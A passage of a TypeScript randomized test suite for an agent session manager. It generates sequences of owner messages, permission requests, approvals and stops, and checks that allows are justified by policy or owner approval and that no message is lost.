    chance: (probability) => next() < probability,
  };
}

/** Stands in every text that comes in. It has a space in it, so it is nobody's name. */
const MARK = 'TEXT LEAKED';

function textIn(what: string): string {
  return `${MARK} in ${what}`;
}

const MODES: readonly Mode[] = ['ask', 'auto'];
const TOOLS = Object.keys(VERDICTS);

/** What the policy of a generated sequence answers: a verdict, an exception, or something that is no verdict. */
type Answer = Decision | 'throws' | 'garbage';

const ANSWERS: readonly Answer[] = [
  { verdict: 'allow', rule: 'read-in-cwd' },
  { verdict: 'allow', rule: 'command-auto' },
  { verdict: 'ask', rule: 'command' },
  { verdict: 'ask', rule: 'network' },
  { verdict: 'deny', rule: 'protected-path' },
  { verdict: 'deny', rule: 'escalation-unavailable' },
  { verdict: 'deny', rule: 'edit-outside' },
  'throws',
  'garbage',
];

/**
 * What has become of a message. It waits until an agent gets it or it is taken back: with a
 * retraction or a stop of the owner, or with a thread that is gone. One that answers a request
 * never waits. One that waits at rest when the session is told that its project is gone is
 * dropped with that word. The continue message alone can also go with the conversation it was
 * made for.
 */
type Fate =
  | 'waiting'
  | 'handed to an agent'
  | 'used as an answer'
  | 'taken back'
  | 'dropped with its project'
  | 'gone with its conversation';

/** One generated sequence: the session, the dice, the policy as it is at the moment, and what was asked. */
type World = {
  play: Play;
  roll: Dice;
  answers: Map<string, Record<Mode, Answer>>;
  /** Every permission request that was handed in, by its call id. */
  asked: Map<string, PermissionRequest>;
  /** How often each call was answered. */
  answered: Map<string, number>;
  /** The id of every approval that was ever open. */
  approvals: string[];
  /** The id of every message that was handed in. */
  messages: string[];
  /** The mode the agent that is open was last told; undefined when it was told none. */
  told?: Mode;
  /**
   * Whether the agent that was opened last was opened to go on with a conversation: its
   * `agent_open` named an agent session id to resume. Undefined before the first agent.
   */
  resumes?: boolean;
  /** What has become of every message the session took, by its id. */
  fates: Map<string, Fate>;
  /** The id of every message that waited when the owner took back the message its task began with. */
  withdrawn: Set<string>;
  /** A stop of the owner that nothing has answered yet. */
  owed: boolean;
  /** A stop of the owner took a message of the owner back, and nothing has answered it yet. */
  tookBack: boolean;
  /** The owner started afresh while the agent the session has was closing, or closed it by starting afresh. */
  afresh: boolean;
  /**
   * The mode the control card was last drawn with: where it was said, and where it was redrawn.
   * A card the record was read with shows the mode of that record. Undefined while there is none.
   */
  shown?: Mode;
  /** A turn has begun, and the owner has not been told how it ended. */
  turnOwed: boolean;
  /** A stop of the owner came while the session was on its way to an agent or its agent was closing. */
  ownerStopped: boolean;
  /** The waiting messages that stops of the owner took back on that way. */
  taken: number;
  /** A stop found a turn in progress. */
  cut: boolean;
  /**
   * The messages that were handed to the agent while the turn ran that is in progress, or that
   * was cut and whose end the owner has not been told.
   */
  handed: number;
  /** How many of them came with the hand-over that began that turn, behind its first message. */
  behindFirst: number;
  serial: number;
};

function worldOf(seed: number): World {
  const roll = dice(seed);
  // The message that waits from before is, in every other sequence, the one the session began with.
  const old = message('m-old', textIn('an old message'));
  const left = seed % 2 === 0 ? { ...old, directives: textIn('the choices of an old message') } : old;
  const record = recordOf({
    mode: roll.pick(MODES),
    phase: roll.chance(0.1) ? 'failed' : 'dormant',
    waiting: roll.chance(0.2) ? [left] : [],
    ...(roll.chance(0.3) ? { agentSessionId: AGENT_SESSION, controlTs: CONTROL_TS } : {}),
  });
  const play = new Play(record);
  play.autoAvailable = roll.chance(0.8);
  const world: World = {
    play,
    roll,
    answers: new Map(TOOLS.map((tool) => [tool, { ...(VERDICTS[tool] as Record<Mode, Decision>) }])),
    asked: new Map(),
    answered: new Map(),
    approvals: [],
    messages: ['m-old'],
    fates: new Map(record.waiting.map((waits) => [waits.id, 'waiting'])),
    withdrawn: new Set(),
    owed: false,
    tookBack: false,
    afresh: false,
    ...(record.controlTs === undefined ? {} : { shown: record.mode }),
    turnOwed: false,
    ownerStopped: false,
    taken: 0,
    cut: false,
    handed: 0,
    behindFirst: 0,
    serial: 0,
  };
  play.policy = (mode, request) => {
    const answer = world.answers.get(request?.tool)?.[mode];
    if (answer === undefined || answer === 'throws') throw new Error('the policy cannot judge');
    if (answer === 'garbage') return untyped<Decision>({ verdict: 'perhaps', rule: 7 });
    return answer;
  };
  return world;
}

function serial(world: World): number {
  world.serial += 1;
  return world.serial;
}

function messageIn(world: World): OwnerMessage {
  const id = `m-${serial(world)}`;
  world.messages.push(id);
  return message(id, textIn('a message'));
}

/** The message of a `begin`, as the bridge hands it in: with the choices it made besides its text. */
function firstIn(world: World): OwnerMessage {
  return { ...messageIn(world), directives: textIn('the choices of a first message') };
}

function someApproval(world: World): string {
  const open = world.play.state.approvals.map((approval) => approval.record.id);
  if (open.length > 0 && world.roll.chance(0.7)) return world.roll.pick(open);
  if (world.approvals.length > 0 && world.roll.chance(0.8)) return world.roll.pick(world.approvals);
  return 'apr-none';
}

function someCall(world: World): string {
  const open = world.play.state.approvals.map((approval) => approval.callId);
  if (open.length > 0 && world.roll.chance(0.7)) return world.roll.pick(open);
  const asked = [...world.asked.keys()];
  return asked.length > 0 && world.roll.chance(0.8) ? world.roll.pick(asked) : 'call-none';
}

function someMessage(world: World): string {
  const waitingNow = world.play.state.record.waiting.map((waits) => waits.id);
  if (waitingNow.length > 0 && world.roll.chance(0.7)) return world.roll.pick(waitingNow);
  return world.roll.pick(world.messages);
}

function permissionIn(world: World): SessionInput {
  const { roll, play } = world;
  const open = play.state.approvals;
  const request: PermissionRequest = roll.chance(0.03)
    ? untyped<PermissionRequest>(null)
    : {
        // Now and then the id of a request that is still open: a driver must not do it, and may.
        id:
          open.length > 0 && roll.chance(0.15)
            ? roll.pick(open).record.requestId
            : textIn(`request ${serial(world)}`),
        kind: roll.pick<PermissionKind>([
          'command',
          'edit',
          'read',
          'network',
          'other',
          untyped(textIn('a kind')),
        ]),
        tool: roll.chance(0.9) ? roll.pick(TOOLS) : textIn('a tool'),
        summary: textIn('a summary'),
        detail: textIn('a detail'),
        command: textIn('a command'),
        paths: [textIn('a path')],
        host: textIn('a host'),
        cwd: textIn('a directory'),
        escalation: roll.chance(0.2),
      };
  return { type: 'permission', callId: `call-g${serial(world)}`, request };
}

function eventIn(world: World): AgentEvent {
  const { roll } = world;
  const count = (): number => roll.pick([0, 1, 250, 40_000, -1, 1.5, Number.NaN, untyped<number>('7')]);
  return roll.pick<() => AgentEvent>([
    () => ({
      type: 'session',
      agentSessionId: roll.pick([AGENT_SESSION, 'agent-session-2', textIn('a session id'), '']),
      model: textIn('a model'),
    }),
    () => ({ type: 'turn_start' }),
    () => ({ type: 'text', text: roll.pick([textIn('an answer'), '  ', '']) }),
    () => ({
      type: 'step',
      id: `tool-${roll.int(1, 4)}`,
      phase: roll.pick<'start' | 'end'>(['start', 'end']),
      label: textIn('a step'),
      ...(roll.chance(0.3) ? { ok: false } : {}),
    }),
    () => ({
      type: 'usage',
      inputTokens: count(),
      outputTokens: count(),
      ...(roll.chance(0.5) ? { cachedInputTokens: count() } : {}),
      ...(roll.chance(0.5) ? { costUsd: roll.pick([0, 0.01, -1, Number.POSITIVE_INFINITY]) } : {}),
    }),
    () => ({
      type: 'turn_end',
      outcome: roll.pick<TurnOutcome>([
        'completed',
        'completed',
        'interrupted',
        'limit',
        'failed',
        untyped('done'),
      ]),
      ...(roll.chance(0.3)
        ? {
            error: {
              class: roll.pick<ErrorClass>(['server', 'network', untyped('odd')]),
              message: textIn('an error'),
            },
          }
        : {}),
      ...(roll.chance(0.25) ? { more: true } : {}),
    }),
    () => ({ type: 'fatal', message: textIn('a death'), resumable: roll.chance(0.6) }),
  ])();
}

/** What a turn that goes its ordinary way reports: text, steps, what it used, and in the end that it is over. */
function turnEventIn(world: World): AgentEvent {
  const { roll } = world;
  return roll.pick<() => AgentEvent>([
    () => ({ type: 'text', text: textIn('an answer') }),
    () => ({ type: 'text', text: textIn('an answer') }),
    () => ({ type: 'step', id: `tool-${roll.int(1, 3)}`, phase: 'start', label: textIn('a step') }),
    () => ({ type: 'step', id: `tool-${roll.int(1, 3)}`, phase: 'end', label: textIn('a step') }),
    () => ({ type: 'usage', inputTokens: roll.int(0, 5000), outputTokens: roll.int(0, 900) }),
    () => ({ type: 'turn_end', outcome: 'completed' }),
    () => ({ type: 'turn_end', outcome: 'completed' }),
    () => ({ type: 'turn_end', outcome: 'completed', more: true }),
    () => eventIn(world),
  ])();
}

function timerIn(world: World): TimerName {
  const { roll } = world;
  return roll.pick<() => TimerName>([
    () => 'idle',
    () => 'turn',
    () => 'tick',
    () => `remind:${someApproval(world)}`,
    () => `expire:${someApproval(world)}`,
    () => untyped<TimerName>(roll.pick(['remind:', 'weekly', textIn('a timer')])),
  ])();
}

/** An input whose fields are not what its type says. */
function malformedIn(world: World): SessionInput {
  return untyped<SessionInput>(
    world.roll.pick<unknown>([
      { type: 'message', message: null },
      { type: 'begin', message: { id: 7, text: textIn('a message') } },
      { type: 'message', message: { id: 'm-x' } },
      { type: 'agent', event: null },
      { type: 'agent', event: { type: textIn('an event') } },
      { type: 'agent', event: { type: 'text' } },
      { type: 'agent', event: { type: 'step' } },
      { type: 'agent', event: { type: 'turn_end' } },
      { type: 'posted', slot: 'control', ref: null },
      { type: 'posted', slot: { approval: 7 }, ref: ref(CARD_TS) },
      { type: 'posted', slot: textIn('a slot'), ref: ref(CARD_TS) },
      { type: 'post_failed', slot: null },
      { type: 'permission', callId: 7, request: requestOf('Bash') },
      { type: 'permission_void' },
      { type: 'approval_click' },
      { type: 'retract' },
      { type: 'slot' },
      { type: 'stop', reason: textIn('a reason') },
      { type: 'groups', groups: textIn('groups'), readAt: 0 },
      { type: 'open_failed', message: 7 },
      { type: textIn('a type') },
      {},
    ]),
  );
}

/** Any input at all, whatever the stage. */
function anyInput(world: World): SessionInput {
  const { roll, play } = world;
  return roll.pick<() => SessionInput>([
    () => ({ type: 'begin', message: firstIn(world) }),
    () => ({ type: 'message', message: messageIn(world) }),
    // A message of the owner that is handed in with the mark of the continue message.
    () => ({ type: roll.pick(['begin', 'message']), message: { ...messageIn(world), continuation: true } }),
    () => ({ type: 'retract', messageId: someMessage(world) }),
    () => stop(roll.pick(REASONS)),
    () => setMode(roll.pick(MODES), roll.chance(0.5)),
    () =>
      click(
        someApproval(world),
        roll.pick(['approve', 'deny', 'approve_auto', untyped<ApprovalChoice>(textIn('a choice'))]),
        roll.pick([ref(CARD_TS), ref(OTHER_TS), untyped<MessageRef>(null)]),
      ),
    () => resume,
    () => fresh,
    () => projectGone,
    () => granted,
    () => ({ type: 'slot', granted: false, position: roll.pick([1, 2, 7, Number.NaN]) }),
    () => evict,
    () => fire(timerIn(world)),
    () => ({
      type: 'wake',
      awayMs: roll.pick([1, 90 * SECOND, 3 * 60 * MINUTE, 0, -5, Number.NaN, Number.POSITIVE_INFINITY]),
    }),
    () => ({
      type: 'groups',
      groups: roll.pick([[4242], [4242, 4243], [], [0, 1, -3, 2.5, 77, 77]]),
      readAt: roll.pick([play.now, play.now - SECOND, Number.NaN]),
    }),
    () => opened,
    () => ({ type: 'open_failed', message: textIn('a failure to open') }),
    () => agent(eventIn(world)),
    () => ended,
    () => permissionIn(world),
    () => ({ type: 'permission_void', callId: someCall(world) }),
    () => ({ type: 'send_failed', id: someMessage(world) }),
    () => ({ type: 'mode_applied', when: roll.pick<'now' | 'next_turn'>(['now', 'next_turn']) }),
    () => ({
      type: 'posted',
      slot: roll.pick<'control' | 'activity' | { approval: string }>([
        'control',
        'activity',
        { approval: someApproval(world) },
      ]),
      ref: ref(roll.pick([CONTROL_TS, ACTIVITY_TS, CARD_TS])),
    }),
    () => ({ type: 'post_failed', slot: roll.chance(0.2) ? 'control' : { approval: someApproval(world) } }),
    () => threadGone,
    () => malformedIn(world),
  ])();
}

/** An input that is likely where the session is: the sequences go deep because most inputs are of this kind. */
function likelyInput(world: World): SessionInput {
  const { roll, play } = world;
  const some = (...makers: (() => SessionInput)[]): SessionInput => roll.pick(makers)();
  const messageNow = (): SessionInput => ({ type: 'message', message: messageIn(world) });
  const unposted = play.state.approvals.find((open) => open.postedAt === undefined);
  const continueWaits = play.state.record.waiting.some(marked);
  // Where something waits at rest, the session is now and then told that its project is gone.
  const goneWhileWaiting = play.state.record.waiting.length > 0 ? [() => projectGone] : [];
  switch (play.stage) {
    case 'dormant':
      return some(
        () => ({ type: 'begin', message: firstIn(world) }),
        messageNow,
        messageNow,
        () => resume,
        // Where the continue message waits, the owner now and then stops in place of going on.
        ...(continueWaits ? [() => stop('owner')] : []),
        ...goneWhileWaiting,
      );
    case 'queued':
      return some(
        () => granted,
        () => granted,
        () => granted,
        messageNow,
        () => ({ type: 'slot', granted: false, position: roll.int(1, 4) }),
        () => ({ type: 'retract', messageId: someMessage(world) }),
      );
    case 'opening':
      return some(
        () => opened,
        () => opened,
        () => opened,
        () => ({ type: 'open_failed', message: textIn('a failure to open') }),
        messageNow,
        () => stop(roll.pick(REASONS)),
      );
    case 'running':
      return some(
        () => agent(turnEventIn(world)),
        () => agent(turnEventIn(world)),
        () => agent(turnEventIn(world)),
        () => agent(turnEventIn(world)),
        () => permissionIn(world),
        () => permissionIn(world),
        messageNow,
        () => fire(roll.pick<TimerName>(['turn', 'tick'])),
        () => ({ type: 'groups', groups: [4242], readAt: play.now }),
      );
    case 'waiting_approval':
      return some(
        () => (unposted === undefined ? permissionIn(world) : posted(unposted.record.id)),
        () => (unposted === undefined ? permissionIn(world) : posted(unposted.record.id)),
        () => click(someApproval(world), roll.pick(['approve', 'deny', 'approve_auto'])),
        () => click(someApproval(world), roll.pick(['approve', 'deny', 'approve_auto'])),
        messageNow,
        () => permissionIn(world),
        () => ({ type: 'permission_void', callId: someCall(world) }),
        () => setMode(roll.pick(MODES), roll.chance(0.5)),
        () => fire(`expire:${someApproval(world)}`),
        () => fire(`remind:${someApproval(world)}`),
        () => ({ type: 'post_failed', slot: { approval: someApproval(world) } }),
        () => ({ type: 'wake', awayMs: 5 * MINUTE }),
        () => agent(eventIn(world)),
      );
    case 'idle':
      return some(
        messageNow,
        messageNow,
        () => agent(eventIn(world)),
        () => fire('idle'),
        () => evict,
        () => fresh,
        () => resume,
      );
    case 'closing':
      return some(
        () => ended,
        () => ended,
        () => ended,
        messageNow,
        () => agent(eventIn(world)),
        () => resume,
        () => fresh,
        () => stop(roll.pick(REASONS)),
        // Where the continue message waits, the agent now and then dies in a way that loses the conversation.
        ...(continueWaits ? [() => fatal(false, textIn('a death'))] : []),
      );
    case 'failed':
      return some(
        () => fresh,
        messageNow,
        () => resume,
        ...goneWhileWaiting,
      );
  }
}

/** The policy changes its mind about one tool under one mode. */
function flip(world: World): void {
  const row = world.answers.get(world.roll.pick(TOOLS));
  if (row !== undefined) row[world.roll.pick(MODES)] = world.roll.pick(ANSWERS);
}

/** What the generated sequences promise, by name. */
type Property =
  | Promised
  | 'answered'
  | 'allows'
  | 'stored first'
  | 'logs'
  | 'judge'
  | 'mode'
  | 'messages'
  | 'cap'
  | 'withdrawn'
  | 'rules'
  | 'stops'
  | 'dropped'
  | 'turns'
  | 'taken'
  | 'unread'
  | 'unbegun'
  | 'continued'
  | 'resumed'
  | 'kept'
  | 'gone'
  | 'project'
  | 'onward'
  | 'header';

/**
 * Whether an allow is one the guarantee permits: the first reason why it is not.
 *
 * At once: the policy said allow for this request, under the mode of the moment. After an
 * approval: the owner approved it with a button the card offers and the policy, asked under the
 * mode of the moment, said allow or ask; or the owner switched to automatic and the policy said
 * allow under that mode. An allow after an approval carries the digest of what was approved.
 */
function unjustified(
  world: World,
  permit: Permit,
  step: Step,
  judgedNow: readonly Judgement[],
): string | undefined {
  const { input, before, after, effects } = step;
  const modeBefore: Mode = world.play.autoAvailable && before.record.mode === 'auto' ? 'auto' : 'ask';
  const judgements = judgedNow.filter((judgement) => judgement.request === world.asked.get(permit.callId));
  const open = before.approvals.find((approval) => approval.callId === permit.callId);
  if (open === undefined) {
    if (input.type !== 'permission' || input.callId !== permit.callId)
      return 'an allow for a call that was not just made';
    const [judgement, ...more] = judgements;
    if (judgement === undefined || more.length > 0) return 'an allow without one judgement of the policy';
    if (judgement.verdict !== 'allow' || judgement.mode !== modeBefore)
      return 'an allow the policy did not give';
    if (permit.subjectHash !== undefined) return 'a digest on an allow that nobody approved';
    return undefined;
  }
  if (permit.subjectHash !== sha256(approvalSubject(open.request)))
    return 'an allow that does not carry what was approved';
  const stored = of(effects, 'put_approval').find((effect) => effect.record.id === open.record.id);
  if (stored?.record.state === 'approved') {
    if (input.type !== 'approval_click' || input.approvalId !== open.record.id)
      return 'approved without a click on it';
    if (input.choice !== 'approve' && input.choice !== 'approve_auto')
      return 'approved by a click that does not approve';
    if (!open.record.offers.includes(input.choice)) return 'approved by a button the card does not have';
    const judgement = judgements[0];
    if (judgement === undefined || judgement.mode !== modeBefore)
      return 'approved without asking the policy again';
    if (judgement.verdict !== 'allow' && judgement.verdict !== 'ask')
      return 'approved although the policy did not agree';
    return undefined;
  }
  if (stored?.record.state === 'allowed') {
    if (before.record.mode === 'auto' || after.record.mode !== 'auto')
      return 'allowed without a switch to automatic';
    if (!judgements.some((judgement) => judgement.mode === 'auto' && judgement.verdict === 'allow')) {
      return 'allowed although the policy did not allow it under automatic mode';
    }
    return undefined;
  }
  return `an allow for an approval that is ${stored?.record.state}`;
}

/**
 * An agent that is open has been told the mode its requests are judged under: when it was opened,
 * and with every switch since. An agent that runs under another mode than the session would ask
 * too little, or be allowed too little.
 */
function unheard(world: World, step: Step, fail: (property: Property, problem: string) => void): void {
  const { play } = world;
  for (const effect of step.effects) {
    if (effect.type === 'agent_open') delete world.told;
    if (effect.type === 'agent_set_mode') world.told = effect.mode;
  }
  if (play.state.agent !== 'open') return;
  const judgedUnder: Mode = play.autoAvailable && play.state.record.mode === 'auto' ? 'auto' : 'ask';
  if (world.told !== judgedUnder) {
    fail('mode', `the agent was last told ${world.told} and its requests are judged under ${judgedUnder}`);
  }
}

/** The messages among `waiting` that a retraction of `messageId` names. */
function retractedBy(waiting: readonly OwnerMessage[], messageId: unknown): OwnerMessage[] {
  return waiting.filter((waits) => waits.id === messageId);
}

/** Whether one of `messages` is the message a session began with: the only kind that carries `directives`. */
function beganWith(messages: readonly OwnerMessage[]): boolean {
  return messages.some((waits) => waits.directives !== undefined);
}

/** Whether a message carries the mark of the continue message. */
function marked(waits: OwnerMessage): boolean {
  return waits.continuation === true;
}

/** The messages of the owner among `waiting`: every one but the continue message. */
function owned(waiting: readonly OwnerMessage[]): OwnerMessage[] {
  return waiting.filter((waits) => !marked(waits));
}

/**
 * Whether an input makes the session forget its conversation: a `fresh` in a stage that forgets
 * the agent session id, which is every stage that does not answer it with `busy`.
 */
function forgetsConversation(step: Step): boolean {
  const { input, before } = step;
  if (input.type !== 'fresh') return false;
  return ['idle', 'dormant', 'failed', 'closing'].includes(before.stage);
}

/** Whether an input tells a session at rest that its project is gone: what waits in it goes with that word. */
function toldProjectGone(step: Step): boolean {
  const { input, before } = step;
  return input.type === 'project_gone' && (before.stage === 'dormant' || before.stage === 'failed');
}

/**
 * Whether an input makes the session take its conversation for lost: a `fatal` event that is not
 * resumable, of an agent the session has, while the record knows an agent session id and neither
 * a stop nor an earlier death is remembered.
 */
function losesConversation(step: Step): boolean {
  const { input, before } = step;
  if (input.type !== 'agent' || input.event?.type !== 'fatal' || input.event.resumable !== false)
    return false;
  const hasAgent = before.agent === 'open' || before.agent === 'closing';
  const known = before.record.agentSessionId !== undefined;
  return hasAgent && known && before.stopping === undefined && before.died === undefined;
}

/**
 * On no day is a message lost, whatever the cap of the day does. A message the owner sends waits,
 * is handed to the agent or answers a request: on no day is it refused. A message that waits
 * leaves the list only for the agent, because the owner took it back (with a retraction of
 * that message or of the one its task began with, with a stop, or with the thread), or because
 * the session, at rest, is told that its project is gone. No message reaches an agent twice,
 * and none that left the list waits again. The continue message alone leaves the list one more
 * way: with its conversation, where the owner drops that (`forgetsConversation`) or a death
 * loses it (`losesConversation`).
 */
function unaccounted(world: World, step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  const handed = of(effects, 'agent_send').map((effect) => effect.message.id);
  const waitsNow = new Set(after.record.waiting.map((waits) => waits.id));
  for (const id of handed) {
    const fate = world.fates.get(id) ?? 'waiting';
    if (fate !== 'waiting') fail('messages', `message ${id} was handed to an agent after it was ${fate}`);
    world.fates.set(id, 'handed to an agent');
  }
  const says = (kind: Saying['kind']): boolean =>
    of(effects, 'say').some((effect) => effect.what.kind === kind);
  // Only what is a message: one whose id or text is none is refused as a whole, and logged.
  const id = input.type === 'begin' || input.type === 'message' ? input.message?.id : undefined;
  if (
    (input.type === 'begin' || input.type === 'message') &&
    typeof id === 'string' &&
    typeof input.message.text === 'string'
  ) {
    const answered =
      before.stage === 'waiting_approval' &&
      of(effects, 'put_approval').some((effect) => effect.record.state === 'superseded');
    if (answered) world.fates.set(id, 'used as an answer');
    else if (!waitsNow.has(id) && !handed.includes(id))
      fail('messages', `message ${id} was neither kept, handed over nor used as an answer`);
  }
  const stopped =
    input.type === 'thread_gone' ||
    (input.type === 'stop' && (input.reason === 'owner' || input.reason === 'thread_gone')) ||
    ((input.type === 'agent_ended' || input.type === 'open_failed') &&
      before.stopping?.reason === 'thread_gone');
  const retracted = input.type === 'retract' ? retractedBy(before.record.waiting, input.messageId) : [];
  const conversationGoes = forgetsConversation(step) || losesConversation(step);
  const projectWent = toldProjectGone(step);
  for (const waited of before.record.waiting) {
    if (waitsNow.has(waited.id) || handed.includes(waited.id)) continue;
    const takenBack = stopped || (says('retracted') && (retracted.includes(waited) || beganWith(retracted)));
    if (takenBack) world.fates.set(waited.id, 'taken back');
    else if (projectWent) world.fates.set(waited.id, 'dropped with its project');
    else if (marked(waited) && conversationGoes) world.fates.set(waited.id, 'gone with its conversation');
    else fail('messages', `message ${waited.id} left the waiting list without a reason`);
  }
  // Where the conversation goes, the continue message does not stay behind without it.
  if (conversationGoes && after.record.waiting.some(marked))
    fail('messages', `the continue message waits on after its conversation went (${input.type})`);
  for (const waits of after.record.waiting) {
    const fate = world.fates.get(waits.id) ?? 'waiting';
    if (fate !== 'waiting') fail('messages', `message ${waits.id} waits after it was ${fate}`);
    else world.fates.set(waits.id, 'waiting');
  }
}

/**
 * In the end every message the session took was handed to an agent once, answered a request, was
 * taken back by the owner, was dropped with a project that is gone, or still waits: the first
 * message of which that is not true.
 */
function lost(world: World): string | undefined {
  const waits = new Set(world.play.state.record.waiting.map((message) => message.id));
  for (const [id, fate] of world.fates) {
    if ((fate === 'waiting') !== waits.has(id)) {
      return `message ${id} was ${fate} and ${waits.has(id) ? 'waits' : 'does not wait'} in the end`;
    }
  }
  return undefined;
}

/**
 * The cap of the day is said only where a turn would have started: after a `begin`, a `message`
 * or a `resume` for a session at rest, for an agent that is idle and for one the cap closes,
 * and where an agent has opened. What waits afterwards is what waited, in its order, and behind
 * it the message of the owner that would have started a turn: a continue, and an agent that has
 * opened, add nothing. The word counts the messages of the owner that wait, which leaves the
 * continue message out, and no turn starts with it. It is kept across a restart exactly where it
 * counts at least one message, whoever asked: a message that waits is not left with its receipt
 * alone. It mentions the owner exactly where nobody asked just now: where an agent has opened
 * for a task that was queued.
 */
function miscounted(step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  const waits = after.record.waiting.map((message) => message.id);
  const own = owned(after.record.waiting).length;
  const brought = input.type === 'begin' || input.type === 'message' ? [input.message?.id] : [];
  const kept = [...before.record.waiting.map((message) => message.id), ...brought];
  const unasked = input.type === 'opened';
  const asked = input.type === 'begin' || input.type === 'message' || input.type === 'resume';
  const held = before.stage === 'dormant' || before.stage === 'idle' || before.capped === true;
  for (const effect of of(effects, 'say')) {
    if (effect.what.kind !== 'daily_cap') continue;
    if (!(asked && held) && !(unasked && before.stage === 'opening'))
      fail('cap', `the cap was said after ${input.type} in ${before.stage}, where no turn would start`);
    if (effect.what.kept !== own)
      fail('cap', `the cap was said with ${effect.what.kept} messages kept where ${own} of the owner wait`);
    if (effect.mention !== unasked)
      fail('cap', `the cap was said after ${input.type} as if ${unasked ? 'somebody' : 'nobody'} had asked`);
    if (effect.durable !== own > 0) {
      const how = effect.durable ? 'to be kept across a restart' : 'not to be kept across a restart';
      fail('cap', `the cap was said ${how} after ${input.type}, with ${own} messages of the owner kept`);
    }
    if (waits.join() !== kept.join())
      fail('cap', `the cap was said after ${input.type}, and [${waits.join()}] wait, not [${kept.join()}]`);
    const starts = effects.some(
      (other) => other.type === 'agent_send' || other.type === 'agent_open' || other.type === 'slot_request',
    );
    if (starts || after.turn !== undefined)
      fail('cap', `the cap was said after ${input.type}, and a turn started or is on its way`);
  }
}

/**
 * Taking back the message a session began with takes the start of the task back: nothing waits
 * afterwards, the word says how many other messages of the owner went with it, the mode is
 * `ask`, and none of them is ever handed to an agent. Any other retraction takes its message
 * alone, and leaves the others and the mode as they are.
 */
function unwithdrawn(world: World, step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  for (const effect of of(effects, 'agent_send')) {
    if (world.withdrawn.has(effect.message.id)) {
      fail('withdrawn', `message ${effect.message.id} reached an agent after its task was taken back`);
    }
  }
  if (input.type !== 'retract') return;
  const retracted = retractedBy(before.record.waiting, input.messageId);
  if (retracted.length === 0) return;
  const others = before.record.waiting.filter((waits) => !retracted.includes(waits));
  const start = beganWith(retracted);
  if (start) for (const waited of before.record.waiting) world.withdrawn.add(waited.id);
  const told = of(effects, 'say').flatMap((effect) =>
    effect.what.kind === 'retracted' ? [effect.what.dropped] : [],
  );
  const dropped = start ? owned(others).length : 0;
  if (told.length !== 1 || told[0] !== dropped) {
    fail('withdrawn', `a retraction that dropped ${dropped} other messages said ${JSON.stringify(told)}`);
  }
  const left = after.record.waiting.map((waits) => waits.id);
  const expected = start ? [] : others.map((waits) => waits.id);
  if (left.join() !== expected.join()) {
    fail('withdrawn', `[${left.join()}] wait after a retraction that leaves [${expected.join()}]`);
  }
  const mode = start ? 'ask' : before.record.mode;
  if (after.record.mode !== mode) {
    fail('withdrawn', `the mode is ${after.record.mode} after a retraction that leaves it as ${mode}`);
  }
}

/**
 * A decided record names the rule of the policy exactly where the policy decided: a request the
 * switch to automatic mode allowed or denied, and one the policy refused when the owner approved
 * it. The rule is the one the log line of its permit names. The record that is stored again with
 * the place of a card names what the decided one named.
 */
function misruled(step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, effects } = step;
  for (const [at, effect] of effects.entries()) {
    if (effect.type !== 'put_approval' || effect.record.state === 'pending') continue;
    const { record } = effect;
    const early = before.decidedEarly.find((decided) => decided.id === record.id);
    if (early !== undefined) {
      if (record.rule !== early.record.rule)
        fail('rules', 'the record stored with the place of a card names another rule than the decided one');
      continue;
    }
    const ownerDenied =
      input.type === 'approval_click' && input.approvalId === record.id && input.choice === 'deny';
    const byPolicy = record.state === 'allowed' || (record.state === 'denied' && !ownerDenied);
    if ((record.rule !== undefined) !== byPolicy) {
      const names = record.rule === undefined ? 'names no rule' : 'names a rule';
      fail('rules', `a record that is ${record.state} after ${input.type} ${names}`);
      continue;
    }
    const line = effects[at + 2];
    if (record.rule !== (line?.type === 'log' ? line.fields?.rule : undefined))
      fail('rules', 'a record names another rule than the log line of its permit');
  }
}

/**
 * A stop of the owner is answered: at once where nothing has to end first, and otherwise by the
 * time the session has no agent any more. The answer is that the task stopped, that it was
 * cancelled before it began, that nothing was running, that the messages which waited were
 * taken back, or that the agent died. A shutdown and a thread that is gone speak for themselves,
 * or not at all: a stop of the owner that meets one of them is owed no answer of its own, unless
 * it took a message of the owner back. That message had its receipt, so such a stop is answered
 * also where it meets a shutdown: only in a thread that is gone it goes without an answer.
 */
function unanswered(world: World, step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  const under = before.stopping?.reason;
  const gone = input.type === 'thread_gone' || (input.type === 'stop' && input.reason === 'thread_gone');
  if (input.type === 'stop' && input.reason === 'owner' && under !== 'thread_gone') {
    if (under !== 'shutdown') world.owed = true;
    if (owned(after.record.waiting).length < owned(before.record.waiting).length) world.tookBack = true;
  }
  if (gone || (input.type === 'stop' && input.reason === 'shutdown')) world.owed = false;
  if (gone) world.tookBack = false;
  const answers = of(effects, 'say').some(
    (effect) =>
      effect.what.kind === 'stopped' ||
      effect.what.kind === 'cancelled_before_start' ||
      effect.what.kind === 'nothing_running' ||
      effect.what.kind === 'waiting_dropped' ||
      effect.what.kind === 'agent_died',
  );
  if (answers) {
    world.owed = false;
    world.tookBack = false;
  }
  if (world.owed && after.agent === 'none')
    fail('stops', `a stop of the owner got no answer (${input.type} in ${before.stage})`);
  if (world.tookBack && after.agent === 'none') {
    fail(
      'stops',
      `a stop of the owner that took a message of the owner back got no answer (${input.type} in ${before.stage})`,
    );
  }
}

/**
 * A stop of the owner that finds a session at rest takes back everything that waits, and says
 * what it took from the owner: that the messages of the owner which waited were dropped, and
 * how many, or that nothing was running where none of the owner waited. So "nothing is running"
 * is never the answer to an input that dropped a message of the owner, and the word about
 * messages that were dropped counts exactly the owner's that left the list, is kept across a
 * restart and mentions nobody. The continue message goes with the others and is not counted.
 */
function passedOver(step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  const waited = owned(before.record.waiting).length;
  const left = waited - owned(after.record.waiting).length;
  const atRest = before.stage === 'dormant' || before.stage === 'failed';
  const says = of(effects, 'say');
  if (input.type === 'stop' && input.reason === 'owner' && atRest) {
    const expected: Saying =
      waited > 0 ? { kind: 'waiting_dropped', count: waited } : { kind: 'nothing_running' };
    const told = says.map((effect) => effect.what);
    if (JSON.stringify(told) !== JSON.stringify([expected]) || after.record.waiting.length > 0) {
      const where = `a stop of the owner in ${before.stage} with ${waited} messages of the owner waiting`;
      fail(
        'dropped',
